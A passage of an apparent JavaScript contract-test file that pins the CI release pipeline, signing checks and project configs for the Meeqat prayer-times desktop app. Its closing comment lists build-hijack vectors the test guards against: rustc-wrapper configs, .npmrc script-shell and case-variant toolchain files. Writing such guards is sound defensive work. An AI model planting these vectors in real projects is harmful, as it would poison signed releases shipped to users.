box');\n  }\n  const sigRaw = Buffer.from(lines[1].trim(), 'base64');\n  if (sigRaw.length !== 74) {\n    fail(name + '.sig body is not alg[2] || key_id[8] || signature[64]');\n  }\n  const alg = sigRaw.subarray(0, 2).toString('ascii');\n  if (alg !== 'ED' && alg !== 'Ed') {\n    fail(name + '.sig unknown algorithm tag ' + alg);\n  }\n  if (!sigRaw.subarray(2, 10).equals(keyId)) {\n    fail(name + '.sig key id does not match fixture pubkey');\n  }\n  const signature = sigRaw.subarray(10);\n  const trusted = lines[2].slice('trusted comment: '.length);\n  const fields = trusted.split('\\t');\n  if (!fields.includes('file:' + name)) {\n    fail(name + '.sig trusted comment does not name this file: ' + trusted);\n  }\n  if (!fields.includes('version:0.1.0')) {\n    fail(name + '.sig trusted comment is not bound to version 0.1.0: ' + trusted);\n  }\n  const fileBytes = fs.readFileSync(path.join(dir, name));\n  const message = alg === 'ED'\n    ? crypto.createHash('blake2b512')\n        .update(fileBytes).digest()\n    : fileBytes;\n  if (!crypto.verify(null, message, publicKey, signature)) {\n    fail(name + ' signature does not verify');\n  }\n  const globalSig = Buffer.from(lines[3].trim(), 'base64');\n  if (globalSig.length !== 64 || !crypto.verify(\n      null,\n      Buffer.concat([signature, Buffer.from(trusted, 'utf8')]),\n      publicKey, globalSig)) {\n    fail(name + '.sig global signature does not verify');\n  }\n  console.log('Signer fixture verified ' + name);\n}\nNODE\n"
    },
    {
      "uses": "dtolnay/rust-toolchain@e3de266d830a87de7ef0d2a8fd0427848d6e58f1",
      "with": {
        "toolchain": "1.100.1",
        "components": "clippy, rustfmt"
      }
    },
    {
      "name": "Install Tauri Linux deps (for cargo check/test)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "sudo apt-get update\nsudo apt-get install -y libwebkit2gtk-4.1-dev libayatana-appindicator3-dev libxdo-dev librsvg2-dev patchelf\n"
    },
    {
      "uses": "Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0",
      "with": {
        "workspaces": "src-tauri"
      }
    },
    {
      "name": "cargo fmt --check",
      "if": "matrix.platform == 'ubuntu-latest'",
      "working-directory": "src-tauri",
      "run": "cargo fmt --check"
    },
    {
      "name": "cargo clippy",
      "working-directory": "src-tauri",
      "run": "cargo clippy --locked --all-targets -- -D warnings"
    },
    {
      "name": "cargo test",
      "working-directory": "src-tauri",
      "run": "cargo test --locked"
    },
    {
      "name": "Upload check pass marker",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "check-passed-${{ matrix.platform }}",
        "path": "package.json",
        "retention-days": 14,
        "overwrite": true
      }
    }
  ],
  "build": [
    {
      "name": "Download check pass marker (own platform gate)",
      "uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      "with": {
        "name": "check-passed-${{ matrix.platform }}",
        "path": ".check-gate"
      }
    },
    {
      "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      "with": {
        "persist-credentials": false
      }
    },
    {
      "uses": "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce",
      "with": {
        "node-version": "24.22.1"
      }
    },
    {
      "uses": "dtolnay/rust-toolchain@e3de266d830a87de7ef0d2a8fd0427848d6e58f1",
      "with": {
        "toolchain": "1.100.1"
      }
    },
    {
      "uses": "Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0",
      "with": {
        "workspaces": "src-tauri"
      }
    },
    {
      "name": "Install Tauri Linux deps (Linux build)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "sudo apt-get update\nsudo apt-get install -y libwebkit2gtk-4.1-dev libayatana-appindicator3-dev libxdo-dev librsvg2-dev patchelf xvfb\n"
    },
    {
      "name": "Install frontend tooling (Tauri CLI only, from lockfile)",
      "run": "npm ci --no-audit --no-fund --ignore-scripts"
    },
    {
      "name": "Generate platform icons from icon.png",
      "run": "npx --no-install tauri icon src-tauri/icons/icon.png"
    },
    {
      "name": "Build app (unsigned; macOS ad-hoc)",
      "uses": "tauri-apps/tauri-action@fce9c6108b31ea247710505d3aaaa893ee6768d4",
      "with": {
        "args": "${{ matrix.args }}"
      }
    },
    {
      "name": "Self-test + UI test (Windows)",
      "if": "matrix.platform == 'windows-latest'",
      "run": "foreach ($mode in @('--self-test', '--ui-test')) {\n  $p = Start-Process -FilePath 'src-tauri/target/release/meeqat.exe' -ArgumentList $mode -Wait -PassThru -NoNewWindow\n  Write-Host \"$mode exit code: $($p.ExitCode)\"\n  if ($p.ExitCode -ne 0) { exit $p.ExitCode }\n}\n"
    },
    {
      "name": "Self-test + UI test (macOS)",
      "if": "matrix.platform == 'macos-latest'",
      "run": "bin=\"$(ls -d src-tauri/target/release/bundle/macos/*.app)/Contents/MacOS/meeqat\"\n\"$bin\" --self-test\n\"$bin\" --ui-test\n"
    },
    {
      "name": "Self-test + UI test (Linux)",
      "if": "matrix.platform == 'ubuntu-latest'",
      "run": "xvfb-run -a src-tauri/target/release/meeqat --self-test\nxvfb-run -a src-tauri/target/release/meeqat --ui-test\n"
    },
    {
      "name": "Upload portable exe (Windows)",
      "if": "matrix.platform == 'windows-latest'",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "meeqat-windows-portable",
        "retention-days": 14,
        "overwrite": true,
        "path": "src-tauri/target/release/meeqat.exe",
        "if-no-files-found": "error"
      }
    },
    {
      "name": "Upload Windows installer",
      "if": "matrix.platform == 'windows-latest'",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "meeqat-windows-nsis",
        "retention-days": 14,
        "overwrite": true,
        "path": "src-tauri/target/release/bundle/nsis/*.exe",
        "if-no-files-found": "error"
      }
    },
    {
      "name": "Upload Linux AppImage + deb",
      "if": "matrix.platform == 'ubuntu-latest'",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "meeqat-linux",
        "retention-days": 14,
        "overwrite": true,
        "path": "src-tauri/target/release/bundle/appimage/*.AppImage\nsrc-tauri/target/release/bundle/deb/*.deb\n",
        "if-no-files-found": "error"
      }
    },
    {
      "name": "Archive macOS app bundle (unsigned updater artifact)",
      "if": "matrix.platform == 'macos-latest'",
      "run": "cd src-tauri/target/release/bundle/macos\ncount=\"$(ls -d *.app | wc -l | tr -d ' ')\"\nif [ \"$count\" != \"1\" ]; then\n  echo \"Expected exactly one .app bundle, found $count\"\n  ls -la\n  exit 1\nfi\napp=\"$(ls -d *.app)\"\nCOPYFILE_DISABLE=1 tar -czf \"$app.tar.gz\" \"$app\"\nls -l \"$app.tar.gz\"\n"
    },
    {
      "name": "Upload macOS DMG + app archive",
      "if": "matrix.platform == 'macos-latest'",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "meeqat-macos",
        "retention-days": 14,
        "overwrite": true,
        "path": "src-tauri/target/release/bundle/dmg/*.dmg\nsrc-tauri/target/release/bundle/macos/*.app.tar.gz\n",
        "if-no-files-found": "error"
      }
    }
  ],
  "sign": [
    {
      "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      "with": {
        "persist-credentials": false
      }
    },
    {
      "name": "Clear any committed release-assets/dist before download",
      "run": "rm -rf release-assets dist\n"
    },
    {
      "uses": "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce",
      "with": {
        "node-version": "24.22.1"
      }
    },
    {
      "name": "Install signer CLI only (from lockfile, no scripts)",
      "run": "npm ci --no-audit --no-fund --ignore-scripts"
    },
    {
      "name": "Download Windows installer artifact",
      "uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      "with": {
        "name": "meeqat-windows-nsis",
        "path": "dist/windows"
      }
    },
    {
      "name": "Download Linux artifact",
      "uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      "with": {
        "name": "meeqat-linux",
        "path": "dist/linux"
      }
    },
    {
      "name": "Download macOS artifact",
      "uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      "with": {
        "name": "meeqat-macos",
        "path": "dist/macos"
      }
    },
    {
      "name": "Collect release assets",
      "run": "set -euo pipefail\nmkdir -p release-assets\ncollect() {\n  # $1 = glob, $2 = label\n  local matches=($1)\n  if [ \"${#matches[@]}\" != \"1\" ] || [ ! -f \"${matches[0]}\" ]; then\n    echo \"Expected exactly one $2 matching $1, found: ${matches[*]:-none}\"\n    find dist -type f | sort\n    exit 1\n  fi\n  # Round-8 simple item 3: a 0-byte asset would sign\n  # and verify cleanly (a signature over an empty\n  # file is valid) and ship as a broken installer.\n  if [ ! -s \"${matches[0]}\" ]; then\n    echo \"Release asset is empty (0 bytes): ${matches[0]}\"\n    exit 1\n  fi\n  local name\n  name=\"$(basename \"${matches[0]}\")\"\n  if ! printf '%s' \"$name\" | grep -Eq '^[A-Za-z0-9][A-Za-z0-9._-]*$'; then\n    echo \"Release asset name is not URL-safe: $name\"\n    exit 1\n  fi\n  cp \"${matches[0]}\" \"release-assets/$name\"\n  echo \"$2: $name\"\n}\ncollect 'dist/windows/*.exe' 'Windows NSIS installer'\ncollect 'dist/linux/appimage/*.AppImage' 'Linux AppImage'\ncollect 'dist/linux/deb/*.deb' 'Linux deb'\ncollect 'dist/macos/dmg/*.dmg' 'macOS DMG'\ncollect 'dist/macos/macos/*.app.tar.gz' 'macOS updater archive'\nls -l release-assets\n"
    },
    {
      "name": "Sign updater artifacts",
      "env": {
        "TAURI_SIGNING_PRIVATE_KEY": "${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}",
        "TAURI_SIGNING_PRIVATE_KEY_PASSWORD": "${{ secrets.TAURI_SIGNING_PRIVATE_KEY_PASSWORD }}"
      },
      "run": "set -euo pipefail\nversion=\"${GITHUB_REF_NAME#v}\"\nif [ -z \"${TAURI_SIGNING_PRIVATE_KEY:-}\" ]; then\n  echo \"TAURI_SIGNING_PRIVATE_KEY secret is not set; cannot sign.\"\n  exit 1\nfi\nfor file in release-assets/*.exe release-assets/*.AppImage release-assets/*.app.tar.gz; do\n  echo \"Signing $file\"\n  npx --no-install tauri signer sign --app-version \"$version\" \"$file\"\n  test -s \"$file.sig\"\ndone\nls -l release-assets\n"
    },
    {
      "name": "Verify updater signatures against tauri.conf.json pubkey (no secrets)",
      "run": "set -euo pipefail\nnode - <<'NODE'\n'use strict';\nconst fs = require('fs');\nconst path = require('path');\nconst crypto = require('crypto');\nfunction fail(msg) {\n  console.error('Signature verification FAILED: ' + msg);\n  process.exit(1);\n}\nconst conf = JSON.parse(fs.readFileSync('src-tauri/tauri.conf.json', 'utf8'));\nconst pubkeyB64 = conf && conf.plugins && conf.plugins.updater && conf.plugins.updater.pubkey;\nif (!pubkeyB64) fail('plugins.updater.pubkey missing in src-tauri/tauri.conf.json');\nconst pkLines = Buffer.from(pubkeyB64, 'base64').toString('utf8').trim().split(/\\r?\\n/);\nif (pkLines.length !== 2 || !pkLines[0].startsWith('untrusted comment:')) {\n  fail('updater pubkey is not a minisign public-key box');\n}\nconst pkRaw = Buffer.from(pkLines[1].trim(), 'base64');\nif (pkRaw.length !== 42 || pkRaw.subarray(0, 2).toString('ascii') !== 'Ed') {\n  fail('updater pubkey body is not Ed || key_id[8] || key[32]');\n}\nconst keyId = pkRaw.subarray(2, 10);\nconst spkiPrefix = Buffer.from('302a300506032b6570032100', 'hex');\nconst publicKey = crypto.createPublicKey({\n  key: Buffer.concat([spkiPrefix, pkRaw.subarray(10)]),\n  format: 'der',\n  type: 'spki'\n});\nconst version = String(process.env.GITHUB_REF_NAME || '').replace(/^v/, '');\nif (!version) fail('GITHUB_REF_NAME is empty; cannot bind signatures to a version');\nconst names = fs.readdirSync('release-assets');\nconst sigCount = names.filter((n) => n.endsWith('.sig')).length;\nif (sigCount !== 3) fail('expected exactly 3 .sig files in release-assets, found ' + sigCount);\nfunction blake2b512(file) {\n  return new Promise((resolve, reject) => {\n    const hash = crypto.createHash('blake2b512');\n    fs.createReadStream(file).on('data', (chunk) => hash.update(chunk))\n      .on('error', reject).on('end', () => resolve(hash.digest()));\n  });\n}\nasync function verifyOne(pattern, label) {\n  const matches = names.filter((n) => pattern.test(n));\n  if (matches.length !== 1) fail('expected exactly one ' + label + ', found: ' + (matches.join(', ') || 'none'));\n  const name = matches[0];\n  const file = path.join('release-assets', name);\n  let sigText;\n  try {\n    sigText = Buffer.from(fs.readFileSync(file + '.sig', 'utf8').trim(), 'base64').toString('utf8');\n  } catch (err) {\n    fail('cannot read signature for ' + name + ': ' + err.message);\n  }\n  const lines = sigText.trim().split(/\\r?\\n/);\n  if (lines.length !== 4 || !lines[0].startsWith('untrusted comment:') ||\n      !lines[2].startsWith('trusted comment: ')) {\n    fail(name + '.sig is not a 4-line minisign signature box');\n  }\n  const sigRaw = Buffer.from(lines[1].trim(), 'base64');\n  if (sigRaw.length !== 74) fail(name + '.sig body is not alg[2] || key_id[8] || signature[64]');\n  const alg = sigRaw.subarray(0, 2).toString('ascii');\n  if (alg !== 'ED' && alg !== 'Ed') fail(name + '.sig has unknown algorithm tag ' + JSON.stringify(alg));\n  if (!sigRaw.subarray(2, 10).equals(keyId)) {\n    fail(name + ' was signed with a key whose id does not match the pubkey in ' +\n      'src-tauri/tauri.conf.json (wrong/rotated TAURI_SIGNING_PRIVATE_KEY secret?)');\n  }\n  const signature = sigRaw.subarray(10);\n  const trusted = lines[2].slice('trusted comment: '.length);\n  const fields = trusted.split('\\t');\n  if (!fields.includes('file:' + name)) fail(name + '.sig trusted comment does not name this file: ' + trusted);\n  if (!fields.includes('version:' + version)) {\n    fail(name + '.sig trusted comment is not bound to version ' + version + ': ' + trusted);\n  }\n  const message = alg === 'ED' ? await blake2b512(file) : fs.readFileSync(file);\n  if (!crypto.verify(null, message, publicKey, signature)) {\n    fail(name + ' signature does not verify against the pubkey in src-tauri/tauri.conf.json');\n  }\n  const globalSig = Buffer.from(lines[3].trim(), 'base64');\n  if (globalSig.length !== 64 ||\n      !crypto.verify(null, Buffer.concat([signature, Buffer.from(trusted, 'utf8')]), publicKey, globalSig)) {\n    fail(name + '.sig global signature (trusted comment) does not verify');\n  }\n  console.log('Verified ' + name + ' (' + alg + ', version ' + version + ') against tauri.conf.json pubkey');\n}\n(async () => {\n  await verifyOne(/\\.exe$/, 'Windows NSIS installer');\n  await verifyOne(/\\.AppImage$/, 'Linux AppImage');\n  await verifyOne(/\\.app\\.tar\\.gz$/, 'macOS updater archive');\n})().catch((err) => fail(err && err.message ? err.message : String(err)));\nNODE\n"
    },
    {
      "name": "Generate latest.json",
      "env": {
        "REPO": "${{ github.repository }}"
      },
      "run": "set -euo pipefail\npython3 -I - <<'PY'\nimport datetime, glob, json, os, sys\n\ntag = os.environ[\"GITHUB_REF_NAME\"]\nversion = tag[1:] if tag.startswith(\"v\") else tag\nrepo = os.environ[\"REPO\"]\n\ndef one(pattern):\n    matches = sorted(glob.glob(pattern))\n    if len(matches) != 1:\n        sys.exit(f\"expected exactly one {pattern}, found {matches}\")\n    return matches[0]\n\ndef entry(pattern):\n    path = one(pattern)\n    name = os.path.basename(path)\n    with open(path + \".sig\", encoding=\"utf-8\") as fh:\n        signature = fh.read().strip()\n    if not signature:\n        sys.exit(f\"empty signature for {name}\")\n    return {\n        \"signature\": signature,\n        \"url\": f\"https://github.com/{repo}/releases/download/{tag}/{name}\",\n    }\n\nmanifest = {\n    \"version\": version,\n    \"pub_date\": datetime.datetime.now(datetime.timezone.utc)\n    .strftime(\"%Y-%m-%dT%H:%M:%SZ\"),\n    \"platforms\": {\n        \"windows-x86_64\": entry(\"release-assets/*.exe\"),\n        \"linux-x86_64\": entry(\"release-assets/*.AppImage\"),\n        # macos-latest is Apple Silicon; Intel Macs have no\n        # build yet (documented in README).\n        \"darwin-aarch64\": entry(\"release-assets/*.app.tar.gz\"),\n    },\n}\nwith open(\"release-assets/latest.json\", \"w\", encoding=\"utf-8\") as fh:\n    json.dump(manifest, fh, indent=2)\n    fh.write(\"\\n\")\nprint(json.dumps(manifest, indent=2))\nPY\n"
    },
    {
      "name": "Generate SHA256SUMS",
      "run": "set -euo pipefail\ncd release-assets\nfind . -maxdepth 1 -type f ! -name SHA256SUMS -printf '%f\\0' \\\n  | sort -z | xargs -0 sha256sum -- > SHA256SUMS\ncat SHA256SUMS\nsha256sum -c SHA256SUMS\n"
    },
    {
      "name": "Upload signed release assets",
      "uses": "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      "with": {
        "name": "meeqat-signed-release",
        "retention-days": 30,
        "overwrite": true,
        "path": "release-assets/*",
        "if-no-files-found": "error"
      }
    }
  ],
  "publish": [
    {
      "name": "Download signed release assets",
      "uses": "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      "with": {
        "name": "meeqat-signed-release",
        "path": "release-assets"
      }
    },
    {
      "name": "Create or update draft release",
      "env": {
        "GH_TOKEN": "${{ secrets.GITHUB_TOKEN }}",
        "REPO": "${{ github.repository }}"
      },
      "run": "set -euo pipefail\ntag=\"$GITHUB_REF_NAME\"\nls -l release-assets\n# Round-8 simple item 3: re-verify the downloaded\n# assets against SHA256SUMS (generated and self-\n# checked in the sign job) BEFORE any gh mutation,\n# so corruption or substitution between the sign\n# job's upload and this download fails here instead\n# of reaching the draft — dmg/deb carry no updater\n# signature to catch it later. The exact-set check\n# also refuses an unlisted extra file, which\n# sha256sum -c alone would not see. Asset names are\n# URL-safe (enforced at collect time), so the\n# line-based comparison is exact.\nif [ ! -s release-assets/SHA256SUMS ]; then\n  echo \"SHA256SUMS missing or empty in downloaded assets; refusing to publish.\"\n  exit 1\nfi\n(cd release-assets && sha256sum -c SHA256SUMS)\nlisted_assets=\"$(awk '{print $2}' release-assets/SHA256SUMS | sed 's/^\\*//' | LC_ALL=C sort)\"\npresent_assets=\"$(cd release-assets && { ls -1 | grep -vx 'SHA256SUMS' || true; } | LC_ALL=C sort)\"\nif [ \"$listed_assets\" != \"$present_assets\" ]; then\n  echo \"Downloaded assets do not match SHA256SUMS exactly; refusing to publish.\"\n  echo \"Listed in SHA256SUMS:\"; printf '%s\\n' \"$listed_assets\"\n  echo \"Present on disk:\"; printf '%s\\n' \"$present_assets\"\n  exit 1\nfi\nnotes=\"Draft created by CI. Updater artifacts are signed and were verified in CI against the pubkey in tauri.conf.json before this draft was made; SHA256SUMS lists every asset. OS installers are unsigned (no Authenticode / Apple notarization yet), so SmartScreen/Gatekeeper will warn on first launch. Review before publishing.\"\n# TOCTOU guard (round-7 simple item): checking isDraft\n# once at the start was not enough — Ahmed could\n# publish the draft while a re-run was between that\n# check and its delete/upload/edit, and CI would then\n# modify a published release. Re-verify the draft\n# state immediately before EVERY mutating gh call.\n# Honest residual: the GitHub API has no conditional\n# \"only if still draft\" mutation, so a publish landing\n# in the milliseconds between a re-check and its call\n# cannot be excluded entirely; this narrows the window\n# from the whole step to that gap, and every later\n# mutation is refused once publication is observed.\nassert_still_draft() {\n  is_draft=\"$(gh release view \"$tag\" --repo \"$REPO\" --json isDraft --jq .isDraft)\"\n  if [ \"$is_draft\" != \"true\" ]; then\n    echo \"Release $tag is already published; refusing to overwrite its assets.\"\n    exit 1\n  fi\n}\nif gh release view \"$tag\" --repo \"$REPO\" >/dev/null 2>&1; then\n  assert_still_draft\n  # Re-running over an older draft: delete assets that are\n  # not in this run's set (stale names from a previous\n  # attempt would otherwise ship alongside the new ones),\n  # then clobber-upload and refresh title/notes. The\n  # release stays a draft; a published release is refused\n  # above and never touched.\n  local_assets=\"$(cd release-assets && ls -1)\"\n  existing_assets=\"$(gh release view \"$tag\" --repo \"$REPO\" --json assets --jq '.assets[].name')\"\n  printf '%s\\n' \"$existing_assets\" | while IFS= read -r asset; do\n    [ -n \"$asset\" ] || continue\n    if ! printf '%s\\n' \"$local_assets\" | grep -Fxq -- \"$asset\"; then\n      assert_still_draft\n      echo \"Deleting stale draft asset: $asset\"\n      gh release delete-asset \"$tag\" \"$asset\" --repo \"$REPO\" --yes\n    fi\n  done\n  assert_still_draft\n  gh release upload \"$tag\" release-assets/* --repo \"$REPO\" --clobber\n  assert_still_draft\n  gh release edit \"$tag\" --repo \"$REPO\" --title \"Meeqat $tag\" --notes \"$notes\"\nelse\n  gh release create \"$tag\" release-assets/* \\\n    --repo \"$REPO\" \\\n    --draft \\\n    --title \"Meeqat $tag\" \\\n    --notes \"$notes\"\nfi\n"
    }
  ]
};

const EXPECTED_CODEQL_STEPS = {
  "analyze": [
    {
      "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      "with": {
        "persist-credentials": false
      }
    },
    {
      "uses": "github/codeql-action/init@536ab0cf61cdc964bbc218ac93b5274e7c297b2c",
      "with": {
        "languages": "${{ matrix.language }}",
        "build-mode": "${{ matrix.build-mode }}"
      }
    },
    {
      "uses": "github/codeql-action/analyze@536ab0cf61cdc964bbc218ac93b5274e7c297b2c",
      "with": {
        "category": "/language:${{ matrix.language }}"
      }
    }
  ]
};

const EXPECTED_TIMEOUTS = {
  "build": {
    "check": 30,
    "build": 45,
    "sign": 15,
    "publish": 15
  },
  "codeql": {
    "analyze": 30
  }
};

const EXPECTED_DEPENDABOT = {
  "version": 2,
  "updates": [
    {
      "package-ecosystem": "github-actions",
      "directory": "/",
      "schedule": {
        "interval": "weekly"
      },
      "open-pull-requests-limit": 5,
      "cooldown": {
        "default-days": 5
      }
    },
    {
      "package-ecosystem": "npm",
      "directory": "/",
      "schedule": {
        "interval": "weekly"
      },
      "open-pull-requests-limit": 5,
      "cooldown": {
        "default-days": 5
      },
      "groups": {
        "minor-and-patch": {
          "patterns": [
            "*"
          ],
          "update-types": [
            "minor",
            "patch"
          ]
        }
      }
    },
    {
      "package-ecosystem": "cargo",
      "directory": "/src-tauri",
      "schedule": {
        "interval": "weekly"
      },
      "open-pull-requests-limit": 5,
      "cooldown": {
        "default-days": 5
      },
      "groups": {
        "minor-and-patch": {
          "patterns": [
            "*"
          ],
          "update-types": [
            "minor",
            "patch"
          ]
        }
      }
    }
  ]
};

const EXPECTED_PACKAGE_JSON = {
  "description": "Meeqat (ميقات) — calm prayer-times desktop widget for Windows, macOS and Linux",
  "devDependencies": {
    "@tauri-apps/cli": "^2.0.0"
  },
  "engines": {
    "node": "24.22.1"
  },
  "name": "meeqat",
  "private": true,
  "scripts": {
    "check": "node -e \"const fs=require('fs'),cp=require('child_process'),path=require('path');const walk=(d)=>fs.readdirSync(d,{withFileTypes:true}).flatMap(e=>e.isDirectory()?walk(path.join(d,e.name)):e.name.endsWith('.js')?[path.join(d,e.name)]:[]);const files=walk('src').sort();if(!files.length){console.error('no src/**/*.js files found');process.exit(1);}for(const f of files){const r=cp.spawnSync(process.execPath,['--check',f],{stdio:'inherit'});if(r.status!==0)process.exit(r.status||1);}\" && node --test \"tests/*.test.js\"",
    "tauri": "tauri",
    "test": "node --test \"tests/*.test.js\""
  },
  "version": "0.1.0"
};

const EXPECTED_CARGO_TOML = "[package]\nname = \"meeqat\"\nversion = \"0.1.0\"\ndescription = \"Meeqat (ميقات) — calm prayer-times desktop widget\"\nedition = \"2021\"\nrust-version = \"1.100.1\"\nlicense = \"MIT\"\n\n[lib]\nname = \"meeqat_lib\"\ncrate-type = [\"staticlib\", \"cdylib\", \"rlib\"]\n\n[build-dependencies]\ntauri-build = { version = \"2\", features = [] }\n\n[dependencies]\ntauri = { version = \"2\", features = [\"tray-icon\", \"macos-private-api\"] }\ntauri-plugin-autostart = \"2\"\ntauri-plugin-notification = \"2\"\ntauri-plugin-single-instance = \"2\"\ntauri-plugin-window-state = \"2\"\ntauri-plugin-global-shortcut = \"2\"\ntauri-plugin-updater = \"2\"\ntauri-plugin-process = \"2\"\ntauri-plugin-dialog = \"2\"\ntauri-plugin-opener = \"2\"\nserde = { version = \"1\", features = [\"derive\"] }\nserde_json = \"1\"\nreqwest = { version = \"0.12\", default-features = false, features = [\"rustls-tls\", \"http2\"] }\n\n# Windows desktop pinning (src/desktop.rs): WorkerW/SetParent only.\n[target.'cfg(windows)'.dependencies]\nwindows-sys = { version = \"0.101\", features = [\"Win32_Foundation\", \"Win32_UI_WindowsAndMessaging\"] }\n[profile.release]\nopt-level = \"s\"\nlto = true\ncodegen-units = 1\nstrip = true\n";

const EXPECTED_INFO_PLIST = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<!-- Tauri 2 merges an Info.plist placed next to tauri.conf.json into\n     the generated bundle Info.plist (keys here win). Note: wry does\n     not currently support geolocation on macOS, so the \"current\n     location\" button is hidden there and search is the way to set a\n     location. This prompt string stays ready for if/when support\n     lands, so it never denies silently. -->\n<plist version=\"1.0\">\n<dict>\n\t<key>NSLocationWhenInUseUsageDescription</key>\n\t<string>Meeqat uses your location only when you tap \"current location\", to calculate prayer times for where you are. / يستخدم ميقات موقعك فقط عند الضغط على «موقعي الحالي» لحساب مواقيت الصلاة لمكانك.</string>\n</dict>\n</plist>\n";

const EXPECTED_FUNDING = "ko_fi: el3ssal\n";

const EXPECTED_CODEOWNERS = "* @el3ssal\n";

const EXPECTED_PUBKEY = "dW50cnVzdGVkIGNvbW1lbnQ6IG1pbmlzaWduIHB1YmxpYyBrZXk6IEE5MEJCRjAwNzdENkU2RUUKUldUdTV0WjNBTDhMcVQwQWZRTmgwRUtzbStseHhSY3lscklLMTNlUWJHOStYSXN2UDZ3cGtCakYK";

const EXPECTED_FIXTURE_SHA256 = "f0a86bd7d20400955214afdbeef820e575e01fd8931ce7219fa782609bbb34a7";

const EXPECTED_FIXTURE_BYTES = 918;

const ASSERT_FLOORS = {
  "calc.test.js": {
    "asserts": 69,
    "tests": 13
  },
  "features.test.js": {
    "asserts": 27,
    "tests": 5
  },
  "global.test.js": {
    "asserts": 36,
    "tests": 5
  },
  "i18n.test.js": {
    "asserts": 19,
    "tests": 6
  },
  "logic.test.js": {
    "asserts": 98,
    "tests": 19
  },
  "offline.test.js": {
    "asserts": 50,
    "tests": 11
  },
  "placeholder-city.test.js": {
    "asserts": 47,
    "tests": 6
  },
  "regression-2026-12-23-round2.test.js": {
    "asserts": 53,
    "tests": 10
  },
  "regression-2026-12-23-round3.test.js": {
    "asserts": 84,
    "tests": 9
  },
  "regression-2026-12-23.test.js": {
    "asserts": 116,
    "tests": 18
  },
  "round10-ci.test.js": {
    "asserts": 20,
    "tests": 7
  },
  "round10-js.test.js": {
    "asserts": 82,
    "tests": 15
  },
  "round11-ci.test.js": {
    "asserts": 44,
    "tests": 18
  },
  "round11-settings.test.js": {
    "asserts": 45,
    "tests": 17
  },
  "round11-widget.test.js": {
    "asserts": 85,
    "tests": 14
  },
  "round12-ci.test.js": {
    "asserts": 96,
    "tests": 24
  },
  "round12-js.test.js": {
    "asserts": 83,
    "tests": 27
  },
  "round13-ci.test.js": {
    "asserts": 19,
    "tests": 7
  },
  "round13-settings.test.js": {
    "asserts": 60,
    "tests": 13
  },
  "round13-widget.test.js": {
    "asserts": 79,
    "tests": 15
  },
  "round14-ci.test.js": {
    "asserts": 27,
    "tests": 10
  },
  "round14-widget.test.js": {
    "asserts": 41,
    "tests": 9
  },
  "round16-contracts.test.js": {
    "asserts": 41,
    "tests": 7
  },
  "round3-settings.test.js": {
    "asserts": 109,
    "tests": 18
  },
  "round4-settings.test.js": {
    "asserts": 49,
    "tests": 16
  },
  "round4-widget.test.js": {
    "asserts": 90,
    "tests": 9
  },
  "round5-ci.test.js": {
    "asserts": 55,
    "tests": 12
  },
  "round5-js.test.js": {
    "asserts": 101,
    "tests": 15
  },
  "round6-ci.test.js": {
    "asserts": 92,
    "tests": 17
  },
  "round6-settings.test.js": {
    "asserts": 76,
    "tests": 13
  },
  "round6-widget.test.js": {
    "asserts": 68,
    "tests": 9
  },
  "round7-ci.test.js": {
    "asserts": 93,
    "tests": 14
  },
  "round7-js.test.js": {
    "asserts": 91,
    "tests": 14
  },
  "round8-ci.test.js": {
    "asserts": 61,
    "tests": 12
  },
  "round8-js.test.js": {
    "asserts": 91,
    "tests": 20
  },
  "round9-ci.test.js": {
    "asserts": 41,
    "tests": 7
  },
  "round9-js.test.js": {
    "asserts": 84,
    "tests": 16
  },
  "selftest-ci.test.js": {
    "asserts": 9,
    "tests": 2
  },
  "settings.test.js": {
    "asserts": 62,
    "tests": 8
  },
  "themes.test.js": {
    "asserts": 25,
    "tests": 6
  },
  "version.test.js": {
    "asserts": 9,
    "tests": 2
  }
};




// ------------------------------------------------------------------
// مهم 1: tool-directing files anywhere in the tree
// ------------------------------------------------------------------

// Round 11 inventoried src-tauri only. A .cargo/config.toml
// at the ROOT (build.rustc-wrapper executes a committed
// script in check/build and the polluted binary is signed
// later), src-tauri/.cargo/config without extension (the
// TOML filter never saw it), a root rust-toolchain.toml
// (overrides the 1.100.1 pin), or a root .npmrc
// (script-shell) all passed green. The same family: a
// nested package.json (module resolution / type steering
// for src and tests), a root Cargo.toml (workspace
// redirect), a second lockfile for another package
// manager, version-manager pins, and any other hidden
// file — the only reviewed hidden surface is .gitignore
// and .github/. Any of these landing must fail here first.
// Round-13 (مشتبه آمن): every rule is case-insensitive.
// The tests run on ubuntu (case-sensitive), but the build
// runners for Windows/macOS are case-insensitive by
// default: Rust-Toolchain.toml, CARGO.TOML or
// src/Package.json planted in the tree would be found by
// the tool opening the canonical path there while this
// gate stayed green here. A case variant of a reviewed
// file is therefore unreviewed surface, not the reviewed
// file — only the exact canonical path passes.
